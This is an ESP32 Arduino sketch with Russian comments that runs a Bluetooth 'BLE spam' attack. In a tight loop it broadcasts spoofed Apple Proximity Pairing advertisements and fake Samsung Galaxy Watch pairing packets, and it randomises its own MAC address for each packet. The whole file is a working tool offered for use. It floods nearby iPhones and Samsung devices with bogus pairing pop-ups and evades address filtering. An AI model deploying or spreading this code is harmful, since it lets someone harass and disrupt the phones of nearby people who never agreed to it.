#include <NimBLEDevice.h>

// ============================================================
// APPLE (уже есть)
// ============================================================
const uint8_t APPLE_MODELS[][2] = {
  {0x02,0xe6},{0x0a,0x20},{0x0e,0x20},{0x0a,0x07},{0x0c,0x0e},{0x07,0x2f},
  {0x05,0x0a},{0x06,0x0d},{0x06,0x09},{0x05,0x09},{0x05,0x06},{0x03,0x02},
};

// ============================================================
// SAMSUNG (новое — данные из примера)
// ============================================================
const uint8_t PREPENDED_BYTES[] = {0x01,0x00,0x02,0x00,0x01,0x01,0xFF,0x00,0x00,0x43};
const uint8_t watch_ids[] = {0x1A,0x01,0x02,0x03,0x04,0x05,0x06,0x07,0x08,0x09,0x0A,0x0B,0x0C,0x0D,0x0E,0x0F,0x10,0x11,0x12,0x13,0x14,0x15,0x16,0x17,0x18,0x19,0x1A,0x1B,0x1C,0x1D,0x1E,0x1F,0x20};
const uint16_t MANUFACTURER_ID = 0x0075;

// Функция сборки пакета Samsung (возвращает длину, данные в adv)
size_t build_samsung_packet(uint8_t watch_id, uint8_t* adv, size_t max_len) {
  size_t man_len = 2 + sizeof(PREPENDED_BYTES) + 1;
  if (man_len + 5 > max_len) return 0;

  size_t idx = 0;
  // Flags
  adv[idx++] = 0x02; adv[idx++] = 0x01; adv[idx++] = 0x06;
  // Manufacturer Specific Data
  adv[idx++] = (uint8_t)(man_len + 1);
  adv[idx++] = 0xFF;
  adv[idx++] = MANUFACTURER_ID & 0xFF;
  adv[idx++] = MANUFACTURER_ID >> 8;
  memcpy(adv + idx, PREPENDED_BYTES, sizeof(PREPENDED_BYTES));
  idx += sizeof(PREPENDED_BYTES);
  adv[idx++] = watch_id;
  return idx;
}

// ============================================================
// ФУНКЦИИ ОТПРАВКИ
// ============================================================
void advertiseApple() {
  uint8_t addr[6];
  esp_fill_random(addr, 6);
  addr[5] |= 0xC0;
  NimBLEDevice::setOwnAddr(addr);
  NimBLEDevice::setOwnAddrType(BLE_OWN_ADDR_RANDOM);

  NimBLEAdvertisementData data;
  const uint8_t* model = APPLE_MODELS[random(sizeof(APPLE_MODELS) / 2)];
  uint8_t p[31];
  int i = 0;
  p[i++] = 0x1e; p[i++] = 0xff;
  p[i++] = 0x4c; p[i++] = 0x00;
  p[i++] = 0x07; p[i++] = 0x19;
  p[i++] = 0x07;
  p[i++] = model[0]; p[i++] = model[1];
  p[i++] = 0x55;
  while (i < 31) p[i++] = random(256);
  data.addData((char*)p, 31);

  NimBLEAdvertising* pAdv = NimBLEDevice::getAdvertising();
  pAdv->stop();
  pAdv->setAdvertisementData(data);
  pAdv->start();
}

void advertiseSamsung() {
  uint8_t addr[6];
  esp_fill_random(addr, 6);
  addr[5] |= 0xC0;
  NimBLEDevice::setOwnAddr(addr);
  NimBLEDevice::setOwnAddrType(BLE_OWN_ADDR_RANDOM);

  uint8_t adv[31];
  uint8_t watch_id = watch_ids[random(sizeof(watch_ids))];
  size_t len = build_samsung_packet(watch_id, adv, sizeof(adv));

  if (len > 0) {
    NimBLEAdvertisementData data;
    data.addData((char*)adv, len);
    NimBLEAdvertising* pAdv = NimBLEDevice::getAdvertising();
    pAdv->stop();
    pAdv->setAdvertisementData(data);
    pAdv->start();
  }
}

// ============================================================
// SETUP & LOOP
// ============================================================
void setup() {
  Serial.begin(115200);
  NimBLEDevice::init("");
  Serial.println("BLE spam started (Apple + Samsung)");
}

void loop() {
  // Чередуем Apple и Samsung
  advertiseApple();
  delay(40);
  advertiseSamsung();
  delay(40);
}
